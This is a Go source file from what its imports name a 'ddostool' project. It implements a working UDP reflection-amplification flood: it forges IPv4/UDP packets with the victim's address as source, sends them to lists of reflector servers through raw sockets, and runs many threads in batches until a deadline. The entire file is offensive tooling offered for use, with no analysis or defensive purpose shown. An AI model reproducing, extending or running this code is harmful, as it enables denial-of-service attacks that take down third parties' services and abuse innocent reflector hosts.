//go:build linux
// Cr. Vanterion
package amp

import (
	"context"
	"encoding/binary"
	"errors"
	"net"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"ddostool/internal/fastxdp"
	"ddostool/internal/preset"
	"ddostool/internal/stats"
	"ddostool/internal/util"
	"ddostool/internal/vectors"
)

func Run(ctx context.Context, vec string, reflectors []string,
	victim string, dur, thr int, st *stats.Job) error {

	info, ok := vectors.Get(vec)
	if !ok {
		return errors.New("unknown vector")
	}
	vIP := net.ParseIP(victim).To4()
	if vIP == nil {
		return errors.New("bad victim ip")
	}
	var vArr [4]byte
	copy(vArr[:], vIP)

	var reflArr [][4]byte
	for _, r := range reflectors {
		if ip := net.ParseIP(strings.TrimSpace(r)).To4(); ip != nil {
			var a [4]byte
			copy(a[:], ip)
			reflArr = append(reflArr, a)
		}
	}
	if len(reflArr) == 0 {
		return errors.New("no reflectors")
	}
	if thr <= 0 {
		thr = preset.Current.Threads
	}

	rng := fastxdp.NewXorshift(0xC0FFEE1234567890)
	pool := make([][]byte, len(reflArr))
	for i, r := range reflArr {
		sp := uint16(rng.Intn(60000) + 1024)
		pool[i] = buildAmpPacket(vArr, r, info.Port, info.Payload, sp)
	}

	var deadline time.Time
	if dur > 0 {
		deadline = time.Now().Add(time.Duration(dur) * time.Second)
	}

	var wg sync.WaitGroup
	for t := 0; t < thr; t++ {
		wg.Add(1)
		go func(tid int) {
			defer wg.Done()
			runtime.LockOSThread()
			workerAmp(ctx, pool, reflArr, deadline, st, tid)
		}(t)
	}
	wg.Wait()
	return nil
}

func RunPool(ctx context.Context, vec string, reflectorFiles []string,
	victim string, dur, thr int, st *stats.Job) error {
	seen := map[string]struct{}{}
	var all []string
	for _, f := range reflectorFiles {
		for _, line := range util.LoadLines(f) {
			if _, dup := seen[line]; dup {
				continue
			}
			seen[line] = struct{}{}
			all = append(all, line)
		}
	}
	if len(all) == 0 {
		return errors.New("no reflectors in files")
	}
	return Run(ctx, vec, all, victim, dur, thr, st)
}

func workerAmp(ctx context.Context, pool [][]byte, reflArr [][4]byte,
	deadline time.Time, st *stats.Job, tid int) {
	fd, err := fastxdp.OpenRawIPv4()
	if err != nil {
		st.Errors.Add(1)
		return
	}
	defer syscall.Close(fd)
	bs := preset.Current.Batch
	if bs <= 0 || bs > fastxdp.MaxBatch {
		bs = 128
	}
	batch := fastxdp.NewMmsgBatch(fd, bs)
	rng := fastxdp.NewXorshift(uint64(tid+1) * 0x9e3779b9)
	n := len(pool)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			return
		}
		for i := 0; i < bs; i++ {
			idx := rng.Intn(n)
			batch.Add(pool[idx], reflArr[idx])
		}
		sent, err := batch.Flush()
		if err == nil {
			st.Sent.Add(int64(sent))
			st.Bytes.Add(int64(sent * len(pool[0])))
		} else {
			st.Errors.Add(1)
		}
	}
}

func buildAmpPacket(src, dst [4]byte, dstPort uint16, payload []byte, srcPort uint16) []byte {
	udpLen := 8 + len(payload)
	total := 20 + udpLen
	pkt := make([]byte, total)
	pkt[0] = 0x45
	binary.BigEndian.PutUint16(pkt[2:4], uint16(total))
	pkt[8] = 64
	pkt[9] = 17
	copy(pkt[12:16], src[:])
	copy(pkt[16:20], dst[:])
	binary.BigEndian.PutUint16(pkt[20:22], srcPort)
	binary.BigEndian.PutUint16(pkt[22:24], dstPort)
	binary.BigEndian.PutUint16(pkt[24:26], uint16(udpLen))
	copy(pkt[28:], payload)
	return pkt
}
